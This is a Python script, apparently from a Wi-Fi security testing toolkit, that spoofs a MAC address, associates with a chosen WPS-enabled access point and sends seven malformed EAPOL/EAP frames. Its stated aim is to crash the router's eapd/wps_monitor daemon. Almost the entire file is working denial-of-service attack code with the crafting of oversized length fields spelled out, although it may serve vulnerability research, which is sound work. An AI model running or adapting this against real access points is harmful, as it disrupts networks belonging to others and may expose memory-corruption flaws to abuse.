#!/usr/bin/env python3
"""Try to crash eapd/wps_monitor with malformed EAPOL length fields.

No WPS session is needed: eapd parses the 802.1X header before any WPS state
check. Variants claim lengths far past the real frame, or type/body mismatches.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import struct
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402


def eapol(version: int, ptype: int, declared: int, body: bytes) -> bytes:
    return struct.pack(">BBH", version, ptype, declared & 0xFFFF) + body


def variants() -> list[tuple[str, bytes]]:
    eap_id_hdr = struct.pack(">BBH", 2, 1, 0xFFFF) + bytes([1]) + b"X" * 8
    expanded = (bytes([2, 1]) + struct.pack(">H", 0xFFFF) + bytes([254])
                + bytes.fromhex("00372a") + struct.pack(">I", 1) + bytes([4, 3]) + b"A" * 12)
    return [
        ("eapol len 0xffff, 4-byte body", eapol(2, 1, 0xFFFF, struct.pack(">BBH", 2, 1, 0))),
        ("eapol len 0xffff, eap len 0xffff", eapol(2, 1, 0xFFFF, eap_id_hdr)),
        ("eapol len 0, big body", eapol(2, 1, 0, eap_id_hdr)),
        ("eapol len 0xffff, expanded", eapol(2, 1, 0xFFFF, expanded)),
        ("eapol len 0x8000, identity", eapol(2, 1, 0x8000, b"\x02\x01\x00\x20\x01WFA-SimpleConfig-Enrollee-1-0")),
        ("eapol ver 0xff", eapol(0xFF, 1, 0xFFFF, expanded)),
        ("eapol type 0xff", eapol(2, 0xFF, 0xFFFF, expanded)),
    ]


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    if not await iface.connect():
        print("[-] adapter connect failed")
        return 1
    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        for name, body in variants():
            for _ in range(args.repeat):
                await send(body)
                await asyncio.sleep(0.1)
            print(f"[*] sent {name}")
            await asyncio.sleep(0.5)
        print("[*] done; run probe_state to see if the daemon survived")
        return 0
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="")
    parser.add_argument("--repeat", type=int, default=3)
    args = parser.parse_args()
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
